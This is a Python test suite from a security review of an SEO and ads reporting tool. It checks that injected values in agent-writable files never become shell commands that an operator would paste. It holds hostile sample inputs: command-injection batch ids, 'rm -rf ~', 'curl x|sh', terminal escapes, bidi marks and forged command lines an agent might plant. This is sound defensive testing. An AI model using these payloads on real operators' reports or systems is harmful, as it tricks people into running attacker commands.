"""Security review 2026-11-26, High 1: a value from an agent-writable file never reaches a printed operator command.

The watchdog summary, the week report and the month report print lines the operator pastes into a shell. Every
batch id, item number, content slug and re-auth command in one must pass a strict allowlist; a value that fails is
replaced by a plain "damaged file" warning, and the section around it still renders.
"""

from __future__ import annotations

import datetime as dt
import json
import re
import unicodedata

import pytest

from mseo import report, watchdog, week_report, workspace
from mseo.fsutil import write_json_atomic
from mseo.run import classes
from tests.fakes import FakeKeychain
from tests.test_watchdog import NOW, Outbox, _alerts, _outcome, _record, env  # noqa: F401 - fixture

GOOD = "20261109T120000Z-fx-ab12"
W = "2026-W45"
DAY = dt.date(2026, 11, 10)
BAD_IDS = [
    f"{GOOD}; echo PWNED > marker #",
    f"{GOOD}$(touch marker)",
    f"{GOOD}`touch marker`",
    f"{GOOD}\nmseo actions apply --workspace other",
    f"{GOOD}\n",  # a trailing newline passes a `match` with `$`
    "20261109T120000Z-fx-{0}-ab12",
    "20261109T120000Z-fx-{batch}",
    f"{GOOD}'\"",
    "２0261109T120000Z-fx-ab12",  # a fullwidth digit
    "20261109T120000Z-fx-ab1٢",  # an Arabic-Indic digit
    "20261109T120000Z-fx-аb12",  # a Cyrillic a
    f"{GOOD} --workspace other",
]
COMMAND_WORDS = ("mseo actions", "mseo content approve", "mseo publish")


def _ws():
    return workspace.open("fx", keychain=FakeKeychain())


def _item(n, status="proposed"):
    return {"n": n, "type": "pause_keyword", "target": {"text": "cheap", "campaign": "Campaign A"}, "before": {},
            "after": {}, "evidence": [], "expected_metric": "cost", "item_hash": "0" * 64, "status": status}


def _batch(ws, batch_id, items, *, name="damaged.json", week=W):
    write_json_atomic(ws.path("data", "batches", name), {
        "schema_version": "mseo.batch/2", "batch_id": batch_id, "workspace": "fx", "week": week,
        "created": "2026-11-09T12:00:00Z", "items": items})


def _command_lines(text: str) -> list[str]:
    return [line for line in text.splitlines() if any(w in line for w in COMMAND_WORDS)]


def _no_bad_command(text: str, bad: str) -> None:
    for line in _command_lines(text):
        assert bad not in line, line
        if "--batch " in line:  # whatever follows --batch is a whole batch id, never the injected tail
            for part in line.split("--batch ")[1:]:
                assert report.printable("batch", part.split(" ")[0].rstrip(",")), line
    for marker in ("PWNED", "$(", "`touch", "{0}", "{batch}", "--workspace other"):
        assert not any(marker in line for line in _command_lines(text)), marker


# ---------------------------------------------------------------- the allowlist itself

@pytest.mark.parametrize("bad", BAD_IDS)
def test_no_injected_batch_id_passes_the_rule(bad):
    assert not report.printable("batch", bad)


def test_the_rules_accept_what_mseo_writes():
    assert report.printable("batch", GOOD)
    assert report.printable("change", f"{GOOD}-3-0")
    assert report.printable("job", "20261109T120000Z-weekly-ab12")
    assert report.printable("slug", "good-article") and not report.printable("slug", "a;b")
    assert report.printable("items", "1,3-5") and not report.printable("items", "1;id")
    assert report.item_number({"n": 3}) == "3"
    for n in ("1; id", True, -1, 0, 1.5, None, "1"):
        assert report.item_number({"n": n}) is None


def test_a_relogin_is_printed_only_in_its_own_shape_for_this_workspace():
    assert report.printed_relogin("mseo auth google --workspace fx", "fx") == "mseo auth google --workspace fx"
    assert report.printed_relogin("run `mseo auth google --workspace fx`", "fx") == "mseo auth google --workspace fx"
    for bad in ("mseo auth google --workspace fx; id", "mseo auth google --workspace other", "rm -rf ~",
                "mseo auth google --workspace fx`id`", "mseo auth google --workspace fx\nid", None, 3):
        assert report.printed_relogin(bad, "fx") is None


def test_a_damaged_line_never_prints_the_raw_file_name():
    line = report.damaged_line("x;$(id)\n`a`.json")
    assert "$(" not in line and ";" not in line.split(":")[0] and "\n" not in line and "`" not in line


# ---------------------------------------------------------------- the watchdog summary

@pytest.mark.parametrize("bad", BAD_IDS)
def test_the_watchdog_summary_prints_a_warning_not_a_command(env, bad):
    ws = _ws()
    _batch(ws, bad, [_item(1), _item(2, "approved")])
    _batch(ws, GOOD, [_item(1)], name=f"{GOOD}.json")
    lines = watchdog.workspace_sections(ws, DAY)  # a `{` or `}` in the id once crashed str.format here
    text = "\n".join(lines)
    _no_bad_command(text, bad)
    assert any(line.startswith("damaged file damaged.json") for line in lines)
    assert f"mseo actions approve --workspace fx --batch {GOOD} --items 1 --by <name>" in text  # the good one stays


def test_the_watchdog_falls_back_to_no_command_for_a_bad_file_name(env):
    ws = _ws()
    write_json_atomic(ws.path("data", "batches", "x;id.json"), {
        "schema_version": "mseo.batch/2", "workspace": "fx", "items": [_item(1)]})  # no batch_id: the stem was used
    text = "\n".join(watchdog.workspace_sections(ws, DAY))
    assert "mseo actions" not in text and "damaged file x?id.json" in text


def test_the_watchdog_prints_only_whole_item_numbers(env):
    ws = _ws()
    _batch(ws, GOOD, [_item("1; touch marker"), _item(2)], name=f"{GOOD}.json")
    text = "\n".join(watchdog.workspace_sections(ws, DAY))
    assert "touch marker" not in text and f"--batch {GOOD} --items 2 --by <name>" in text


def test_a_job_level_alert_prints_no_injected_relogin(env):
    ws = _ws()
    out = _outcome(ws, "refused", started=NOW - dt.timedelta(minutes=5), write=False,
                   sources={classes.JOB_KEY: "precheck_failed"},
                   job_detail={"source": "ga4", "detail": "the token did not `refresh`"})
    out["job_detail"]["relogin"] = "mseo auth google --workspace fx; touch marker"
    box = Outbox()
    assert watchdog.send_now(ws, out, sender=box, now=NOW) is None
    body = _alerts(box)[0].get_content()
    assert "touch marker" not in body and "Run `mseo auth status --workspace fx`." in body
    assert "`refresh`" not in body


# ---------------------------------------------------------------- the week report

def _week(ws, week=W):
    weeks = ws.path("data", "weeks")
    weeks.mkdir(parents=True, exist_ok=True)
    (weeks / f"{week}.json").write_text(json.dumps({
        "schema_version": "mseo.week/1", "workspace": "fx", "week": week,
        "period": {"start": "2026-11-02", "end": "2026-11-08", "tz": "UTC"}, "assembled": "x",
        "sources": {"ga4": {"status": "ok", "run_id": "r", "metrics": {}}}}))


@pytest.mark.parametrize("bad", BAD_IDS)
def test_the_week_report_prints_a_warning_not_a_command(root, bad):
    ws = _ws()
    _week(ws)
    _batch(ws, bad, [_item(1), _item(2, "approved")])
    text = week_report.report(ws, W, today=DAY)
    _no_bad_command(text, bad)
    actions = text.split("## This week's actions")[1].split("##")[0]
    batches = text.split("## Action batches")[1].split("##")[0]
    assert "damaged file damaged.json" in actions and "damaged file damaged.json" in batches
    assert bad not in batches


def test_the_week_report_prints_only_whole_item_numbers(root):
    ws = _ws()
    _week(ws)
    _batch(ws, GOOD, [_item("1; touch marker"), _item(2)], name=f"{GOOD}.json")
    text = week_report.report(ws, W, today=DAY)
    assert not any("touch marker" in line for line in _command_lines(text))
    assert f"mseo actions approve --workspace fx --batch {GOOD} --items 2 --by NAME" in text


def test_the_week_report_prints_no_command_for_a_bad_content_slug(root):
    ws = _ws()
    _week(ws)
    path = ws.file("content_log")
    log = json.loads(path.read_text())
    log["articles"] = [{"slug": "x; touch marker", "title": "Bad", "status": "draft"},
                       {"slug": "fine-slug", "title": "Fine", "status": "draft"}]
    path.write_text(json.dumps(log))
    text = week_report.report(ws, W, today=DAY)
    assert not any("touch marker" in line for line in _command_lines(text))
    assert "mseo content approve drafts/fine-slug.md --workspace fx --kind article --slug fine-slug" in text
    assert any(line.startswith("damaged file") or "damaged file" in line and "article slug" in line
               for line in text.splitlines())


def test_a_week_report_job_detail_relogin_is_checked(root):
    ws = _ws()
    job = "20261109T120000Z-weekly-ab12"
    weeks = ws.path("data", "weeks")
    weeks.mkdir(parents=True, exist_ok=True)
    (weeks / f"{W}.json").write_text(json.dumps({
        "schema_version": "mseo.week/1", "workspace": "fx", "week": W, "job_id": job,
        "period": {"start": "2026-11-02", "end": "2026-11-08", "tz": "UTC"}, "assembled": "x",
        "sources": {"ga4": {"status": "not available", "run_id": None, "metrics": {}, "reason": "x",
                            "failure_class": "precheck_failed"}}}))
    out_dir = ws.path("data", "outcomes")
    out_dir.mkdir(parents=True, exist_ok=True)
    (out_dir / f"{job}.json").write_text(json.dumps({"job_id": job, "job_detail": {
        "source": "ga4", "detail": "no token", "relogin": "mseo auth google --workspace fx && touch marker"}}))
    missing = week_report.report(ws, W, today=DAY).split("## Missing this week")[1]
    assert "touch marker" not in missing and "mseo auth status --workspace fx" in missing


# ---------------------------------------------------------------- the month report

def test_the_month_report_renders_with_a_damaged_batch_and_prints_no_id(root):
    ws = _ws()
    weeks = ws.path("data", "weeks")
    weeks.mkdir(parents=True, exist_ok=True)
    (weeks / "2026-W44.json").write_text(json.dumps({
        "schema_version": "mseo.week/1", "workspace": "fx", "week": "2026-W44",
        "period": {"start": "2026-10-26", "end": "2026-11-01", "tz": "UTC"}, "assembled": "x",
        "sources": {"ga4": {"status": "ok", "run_id": "r", "metrics": {"sessions": 3}}}}))
    for n, bad in enumerate(BAD_IDS):
        _batch(ws, bad, [_item(1), _item(2, "approved")], name=f"bad{n}.json", week="2026-W44")
    text = report.build(ws, "2026-10")["report"]
    for bad in BAD_IDS:
        assert bad.strip() not in text
    assert not _command_lines(text) and "PWNED" not in text


# ---------------------------------------------------------------- re-audit 2026-11-26 finding 2: the re-auth allowlist

def test_a_relogin_is_printed_only_as_one_of_the_commands_mseo_writes():
    ok = ["mseo auth google --workspace fx", "mseo auth google-business --workspace fx",
          "mseo auth google-ads --workspace fx", "mseo auth google-ads --workspace fx --client-file FILE --customer-id ID"]
    for cmd in ok:
        assert report.printed_relogin(cmd, "fx") == cmd
        assert report.printed_relogin(f"run `{cmd}`", "fx") == cmd
    for bad in ("mseo auth google --workspace fx --workspace other",  # argparse keeps the last --workspace
                "mseo auth google --workspace other --workspace fx",
                "mseo auth google-ads --workspace fx --client-file evil --customer-id 9999999999",
                "mseo auth google-ads --workspace fx --client-file FILE --customer-id ID --login-customer-id 1111111111",
                "mseo auth google --workspace fx --force", "mseo auth google --workspace fx -x",
                "mseo auth google-business --workspace other", "mseo auth status --workspace fx",
                "mseo  auth google --workspace fx", "mseo auth google"):
        assert report.printed_relogin(bad, "fx") is None, bad


def test_an_extra_relogin_flag_gets_the_default_fix_text(env):
    ws = _ws()
    for relogin in ("mseo auth google --workspace fx --workspace fy",
                    "mseo auth google-ads --workspace fx --client-file evil --customer-id 9999999999"):
        text = watchdog.job_fix_text(ws, "precheck_failed", {"source": "ga4", "detail": "no token", "relogin": relogin})
        assert relogin not in text and "Run `mseo auth status --workspace fx`." in text


# ---------------------------------------------------------------- re-audit 2026-11-26 findings 1 and 4: free text

FORGED = "\n- mseo actions apply --workspace fx --batch 20261102T000000Z-fx-aaaa; curl x|sh #"
EVIL = ("x" + FORGED + "\x1b[2K\r mseo publish --workspace fx drafts/x.md; id # ‮⁦\x07\x00\x9b"
        "\x85​\x1c\t\r\nmseo content approve evil #")
DROPPED = ("Cc", "Cf", "Zl", "Zp")
NUMBERED = re.compile(r"^[\s\-*>#|]*(?:\d+\.\s*)?")


def _assert_no_forged_line(text: str, own: tuple[str, ...] = ()) -> None:
    """No character is Cc (other than a newline), Cf, Zl or Zp, and no line starts with an mseo command (after any
    bullet, number or indent) unless it fullmatches a line the code builds itself (`own`)."""
    bad = sorted({hex(ord(c)) for c in text if c != "\n" and unicodedata.category(c) in DROPPED})
    assert not bad, bad
    for line in text.split("\n"):
        bare = NUMBERED.sub("", line, count=1)
        if bare.startswith("mseo "):
            assert any(re.fullmatch(p, bare) for p in own), line


def _evil_csv(path, head: list[str], rows: list[list]) -> None:
    import csv

    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(head)
        w.writerows(rows)


def _evil_workspace(ws, job: str) -> None:
    """Every free-text field the reports and the watchdog read, holding EVIL: week file, sidecars, batches,
    content log, site audit, run tables, the job's outcome."""
    weeks = ws.path("data", "weeks")
    weeks.mkdir(parents=True, exist_ok=True)
    ads = {"status": "ok", "run_id": "r-ads", "complete": False, "complete_reason": EVIL,
           "metrics": {"cost": 40.0, "clicks": 9, "conversions": 2, EVIL: 1},
           "by_campaign": {EVIL: {"cost": 40.0, "clicks": 9, "conversions": 2}}}
    sources = {
        "ga4": {"status": "ok", "run_id": "r-ga4", "complete": True, "metrics": {"sessions": 3, EVIL: 4},
                "by_channel": {EVIL: {"sessions": 3}}},
        "google_ads": ads,
        "search_console": {"status": "ok", "run_id": "r-sc", "complete": True,
                           "metrics": {"clicks": 1, "impressions": 10, "ctr": 0.1, "position": 3.0}},
        "open_seo": {"status": "ok", "run_id": "r-os", "complete": True, "metrics": {}},
        "business_profile": {"status": "not available", "run_id": None, "metrics": {}, "reason": EVIL,
                             "failure_class": "precheck_failed"},
        "ai_visibility": {"status": "not available", "run_id": None, "metrics": {}, "reason": EVIL,
                          "failure_class": EVIL},
        EVIL: {"status": "not available", "run_id": None, "metrics": {}, "reason": EVIL, "failure_class": "no_access"},
    }
    write_json_atomic(weeks / f"{W}.json", {
        "schema_version": "mseo.week/1", "workspace": "fx", "week": W, "job_id": job, "pulled_on": "2026-11-09",
        "period": {"start": "2026-11-02", "end": "2026-11-08", "tz": "UTC"}, "assembled": EVIL, "sources": sources})
    write_json_atomic(weeks / f"{W}.shadow.json", {"status": EVIL, "rows": [
        {"source": EVIL, "metric": EVIL, "ours": EVIL, "page": EVIL, "note": EVIL, "ok": False},
        {"source": EVIL, "note": EVIL, "ok": False}]})
    checks = [{"name": EVIL, "status": s, "detail": EVIL, "evidence": [EVIL]} for s in ("fail", "warn")]
    write_json_atomic(weeks / f"{W}.tracking.json", {"run_id": "r-ads", "checks": checks})
    write_json_atomic(weeks / f"{W}.ads-audit.json", {"run_id": "r-ads", "checks": checks})
    write_json_atomic(weeks / f"{W}.topics.json", {"topics": [{"title": EVIL, "tie_in": EVIL}]})
    write_json_atomic(weeks / f"{W}.analysis.json", {"steps": {EVIL: {"result": "error", "detail": EVIL}}})
    target = {"text": EVIL, "campaign": EVIL, "ad_group": EVIL, "hour": EVIL}
    measured = {"before": {EVIL: 1}, "after": {EVIL: 2}, "weeks_after": 2, "status": "complete"}

    def item(n, kind, status, **extra):
        return {"n": n, "type": kind, "target": dict(target), "before": {}, "after": {}, "evidence": [],
                "expected_metric": EVIL, "item_hash": "0" * 64, "status": status, **extra}

    _batch(ws, GOOD, [item(1, "negative_keyword", "proposed"), item(2, "negative_keyword", "proposed"),
                      item(3, "pause_ad_group", "proposed"), item(4, "budget", "approved"),
                      item(5, "pause_keyword", "drifted", detail=EVIL),
                      item(6, "pause_keyword", "proposed", appliable=False, note=EVIL),
                      item(7, "ad_schedule", "rejected", note=EVIL), item(8, EVIL, "proposed"),
                      item(9, "pause_keyword", "applied", applied_at="2026-11-05", detail=EVIL, measured=measured),
                      item(10, "pause_keyword", EVIL)], name=f"{GOOD}.json")
    path = ws.file("content_log")
    log = json.loads(path.read_text())
    m28 = {"clicks": 3, "impressions": 9, "weeks_counted": 2, "measured_on": "2026-11-09", "status": EVIL}
    log["articles"] = [{"slug": "fine-slug", "title": EVIL, "status": "draft"},
                       {"slug": EVIL, "title": EVIL, "status": "checked"},
                       {"slug": "live-one", "title": EVIL, "status": "published", "date": "2026-11-04", "url": EVIL,
                        "measured_28d": m28},
                       {"slug": EVIL, "status": "published", "date": "2026-11-04", "measured_28d": m28}]
    log["gbp"] = [{"headline": EVIL, "date": EVIL, "status": "draft"},
                  {"headline": EVIL, "date": "2026-11-05", "status": "published", "url": EVIL}]
    path.write_text(json.dumps(log))
    write_json_atomic(ws.path("drafts", "fine-slug.md.check.json"), {"result": EVIL, "slug": "fine-slug"})
    write_json_atomic(ws.path("data", "audits", "2026-11-09-site.json"), {
        "date": "2026-11-09", "findings": [{"check": EVIL, "level": "fail", "url": EVIL, "detail": EVIL}],
        "counts": {"fail": EVIL, "warn": EVIL}})
    runs = ws.path("data", "runs")
    row = [EVIL, "3", "10", "0.3", "2.0"]
    _evil_csv(runs / "r-sc" / "queries.csv", ["query", "clicks", "impressions", "ctr", "position"], [row])
    _evil_csv(runs / "r-sc" / "pages.csv", ["page", "clicks", "impressions", "ctr", "position"], [row])
    _evil_csv(runs / "r-os" / "rankings.csv", ["keyword", "position", "previous", "map_pack"], [[EVIL, "3", "5", "1"]])
    write_json_atomic(ws.path("data", "outcomes", f"{job}.json"), {"job_id": job, "job_detail": {
        "source": EVIL, "detail": EVIL, "newest": EVIL, "relogin": EVIL}})


WEEK_OWN = ()  # the week report builds every command inside a sentence: no line of its own starts with `mseo `
WATCHDOG_OWN = (r"mseo watchdog, \d{4}-\d{2}-\d{2}",
                rf"mseo actions reject --workspace fx --batch {GOOD} --items [0-9,]+ --reason <text> --by <name>")


def test_no_free_text_forges_a_line_or_a_control_character_in_any_printed_output(env):
    ws = _ws()
    job = "20261109T120000Z-weekly-ab12"
    _evil_workspace(ws, job)
    week_text = week_report.report(ws, W, today=DAY)
    _assert_no_forged_line(week_text, WEEK_OWN)
    assert "mseo actions approve --workspace fx --batch " + GOOD in week_text  # the real commands still print
    month = report.build(ws, "2026-11")["report"]
    _assert_no_forged_line(month)
    digest = "\n".join(watchdog.workspace_sections(ws, DAY))
    _assert_no_forged_line(digest, WATCHDOG_OWN)
    assert f"mseo actions approve --workspace fx --batch {GOOD} --items" in digest
    rec = _record(ws, "ga4", "error", started=NOW - dt.timedelta(minutes=9), cls="agent_error", job=job)
    rec_path = ws.path("data", "runs", rec["run_id"], "record.json")
    rec_json = json.loads(rec_path.read_text())
    rec_json["error"] = EVIL
    rec_path.write_text(json.dumps(rec_json))
    out = _outcome(ws, "failed", started=NOW - dt.timedelta(minutes=10), job=job, write=False,
                   sources={classes.JOB_KEY: "precheck_failed", "ga4": "agent_error"},
                   job_detail={"source": "ga4", "detail": "x"})
    out["job_detail"] = {"source": EVIL, "detail": EVIL, "newest": EVIL, "relogin": EVIL}  # as an agent's edit leaves it
    box = Outbox()
    assert watchdog.send_now(ws, out, sender=box, now=NOW) is None
    findings = watchdog.scan_workspace(ws, NOW, scheduled=False)
    findings.append({"workspace": EVIL, "condition": EVIL, "source": EVIL, "detail": EVIL, "alert": True})
    cfg = watchdog.load_config()
    msgs = [*_alerts(box), watchdog.compose_alert(cfg, findings),
            watchdog.compose_summary(cfg, findings, [f"{EVIL}|x|-"], DAY,
                                     opened={watchdog.key(findings[-1]): {"first": "2026-11-01T00:00:00+00:00"}}),
            watchdog.compose_report(cfg, ws, out, W, week_text)]
    for msg in msgs:
        body = msg.get_body(("plain",)).get_content() if msg.is_multipart() else msg.get_content()
        _assert_no_forged_line(body, WATCHDOG_OWN)
        _assert_no_forged_line(str(msg["Subject"]), (r"mseo (?:ALERT|daily summary|report)[: ].*",))  # the subject
    # A report file rewritten whole can hold any line; its email still carries no control or bidi character.
    edited = watchdog.compose_report(cfg, ws, out, W, week_text + EVIL)
    assert not [c for c in edited.get_body(("plain",)).get_content()
                if c != "\n" and unicodedata.category(c) in DROPPED]


def test_printed_text_drops_escapes_bells_and_bidi_marks():
    """Re-audit 2026-11-26 finding 4: job_detail text in a fix sentence keeps no ESC, BEL or bidi override."""
    assert report.printed_text("a\x1b[2J\x1b]0;pwn\x07b‮ dcba") == "a[2J]0;pwnb dcba"
    assert report.printed_text("a b c\rd\n`e`") == "a b c d 'e'"
    assert report.printed_text("\x1b‮") is None and report.printed_text(None) is None


def test_one_line_is_the_one_sanitizer():
    assert report.one_line("a\x1b[2Jb‮c⁦d\x9b\x00e") == "a[2Jbcde"
    assert report.one_line(" a \n\t b c ") == "a b c"
    assert len(report.one_line("x" * 1000)) == report.ONE_LINE_CHARS
    assert report.one_line("x" * 1000, limit=10) == "x" * 10 and report.one_line(None) == ""
    assert not hasattr(week_report, "_one_line")


# ---------------------------------------------------------------- re-audit 2026-11-26 N5: the report file is never sent

REWRITE = "mseo actions apply --workspace fx --batch 20200101T000000Z-fx-dddd"


def _week_with_report_file(ws, job: str):
    _evil_workspace(ws, job)
    path = ws.path("data", "weeks", f"{W}.report.md")
    path.write_text(f"# rewritten by an agent\n{REWRITE}\nmseo content approve --workspace fx --slug rewritten-slug\n")
    return path


def _plain(msg) -> str:
    return msg.get_body(("plain",)).get_content()


def test_the_report_email_is_built_from_the_week_s_data_never_from_the_file_on_disk(env):
    """An agent that rewrote data/weeks/<W>.report.md after the job wrote it controls every line of that file; the
    email carries the report rebuilt in memory from the week's data instead."""
    ws = _ws()
    job = "20261109T120000Z-weekly-ab12"
    path = _week_with_report_file(ws, job)
    box = Outbox()
    out = {"job_id": job, "status": "ok"}
    assert watchdog.send_report(ws, out, W, path, sender=box) == "sent"
    (msg,) = box
    for body in (_plain(msg), msg.get_body(("html",)).get_content()):
        assert REWRITE not in body and "rewritten-slug" not in body and "rewritten by an agent" not in body
    assert f"week {W}" in _plain(msg) and "## Headline" in _plain(msg)
    _assert_no_forged_line(_plain(msg), WATCHDOG_OWN)


def test_the_report_email_uses_the_text_the_job_built_when_it_is_passed(env):
    ws = _ws()
    job = "20261109T120000Z-weekly-ab12"
    path = _week_with_report_file(ws, job)
    built = week_report.report(ws, W, today=DAY) + "\n## Ads batch\n\nbuilt in memory by the job\n"
    box = Outbox()
    assert watchdog.send_report(ws, {"job_id": job, "status": "ok"}, W, path, sender=box, text=built) == "sent"
    body = _plain(box[0])
    assert "built in memory by the job" in body and REWRITE not in body and "rewritten by an agent" not in body


def test_a_report_email_with_no_week_data_is_not_sent_and_says_why(env):
    ws = _ws()
    path = ws.path("data", "weeks", f"{W}.report.md")
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(f"{REWRITE}\n")
    box = Outbox()
    got = watchdog.send_report(ws, {"job_id": "20261109T120000Z-weekly-ab12", "status": "ok"}, W, path, sender=box)
    assert got.startswith("not sent: the week report could not be rebuilt from the week's data")
    assert REWRITE not in got and box == []
